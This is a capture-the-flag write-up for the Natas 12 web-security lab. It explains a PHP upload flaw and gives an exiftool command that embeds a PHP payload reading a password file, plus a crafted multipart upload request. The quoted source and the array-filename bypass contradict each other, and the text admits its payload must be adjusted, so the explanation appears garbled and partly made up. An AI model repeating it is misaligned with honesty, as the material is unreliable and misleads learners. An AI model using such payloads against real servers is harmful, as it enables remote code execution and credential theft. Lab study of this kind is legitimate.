# Natas 12

## Objective

Execute arbitrary PHP code through a file upload feature and read the password for `natas13`.

---

## Vulnerability Category

**Code Injection** — user input passed to `eval()` via EXIF processing

---

## Recon Process

**Browser observations**

- Multipart file upload form accepts images.
- Uploaded JPEG displays if valid.

**Source code analysis**

```php
if (array_key_exists("filename", $_POST)) {
    $filename = $_POST['filename'];  // can be array!
}
// addslashes applied to filename string
$filename = md5($filename) . ".jpg";
move_uploaded_file(...);
// later:
eval('?> ' . file_get_contents("/var/www/natas/natas12/" . $filename));
// exif_read_data on uploaded image with injected metadata
```

**Critical insight:** If **`filename`** is submitted as a **PHP array** (`filename[0]=...`), `addslashes()` behaves differently — enabling quote injection into generated code paths. Combined with **`exif_read_data()`** UserComment injection, PHP code lands inside `eval()`.

**Hypothesis**

Craft a multipart upload where EXIF UserComment contains PHP payload and manipulate `filename` as an array to bypass sanitization.

---

## Vulnerability Analysis

`eval()` on attacker-influenced content is immediate **Remote Code Execution (RCE)**. Weak escaping (`addslashes`) and type confusion (string vs array) break intended filters.

**Developer mistake:** Using `eval()`, trusting uploaded metadata, and failing to validate input types.

**OWASP mapping:** **A03:2021 – Injection**

---

## Step-by-Step Solution

### Step 1 — Create JPEG with malicious EXIF

Use **`exiftool`** or a Python script to set UserComment:

```bash
exiftool -UserComment='<?php echo file_get_contents("/etc/natas_webpass/natas13"); ?>' evil.jpg
```

### Step 2 — Craft multipart POST

Submit upload with array filename trick (exact field names from source):

```http
POST / HTTP/1.1
Host: natas12.natas.labs.overthewire.org
Content-Type: multipart/form-data; boundary=----Boundary

------Boundary
Content-Disposition: form-data; name="filename[0]"

payload
------Boundary
Content-Disposition: form-data; name="filename[1]"

.jpg
------Boundary
Content-Disposition: form-data; name="file"; filename="evil.jpg"
Content-Type: image/jpeg

<BINARY JPEG DATA>
------Boundary--
```

*(Adjust payload structure to match level source — goal is code injection into eval path.)*

### Step 3 — Trigger processing

Reload the page or hit the endpoint that processes uploads — `eval()` executes embedded PHP, printing the password.

### Python automation (common community approach)

Many writeups use a script generating the boundary, array filename fields, and JPEG automatically — run against the target with Basic Auth.

---

## Explanation

PHP's loose typing lets `$_POST['filename']` become an array when duplicate/array keys are sent. `addslashes()` on an array does not produce the escaped string the developer expected. Metadata read by `exif_read_data()` flows into dynamically constructed PHP evaluated at runtime — full server compromise.

```mermaid
flowchart TD
    A[Multipart upload] --> B[Type confusion on filename]
    B --> C[EXIF UserComment with PHP]
    C --> D[eval executes injected code]
    D --> E[Read /etc/natas_webpass/natas13]
```

---

## Prevention

- **Never use `eval()`** on user or file content.
- Validate **`is_string()`** on expected parameters; reject arrays.
- Strip EXIF from uploads; re-encode images server-side.
- Store uploads outside web root with random names.
- Run image processing in isolated workers with no PHP execution.

---

## Skills Practiced

- ✔ Multipart HTTP
- ✔ PHP type juggling
- ✔ EXIF metadata
- ✔ Code injection / RCE concepts
- ✔ Burp Suite

---

## Real World Scenario

ImageMagick/ImageTragick, unsafe deserialization in upload parsers, and SSTI in document preview pipelines mirror this pattern: user-supplied files become code or commands.

**Example:** A profile photo service passed uploaded SVG to a renderer that executed embedded `<script>` — leading to SSRF and internal network access.

---

## References

- [OWASP — Unrestricted Upload of File with Dangerous Type](https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload)
- [PHP — exif_read_data](https://www.php.net/manual/en/function.exif-read-data.php)
- [PortSwigger — File upload vulnerabilities](https://portswigger.net/web-security/file-upload)
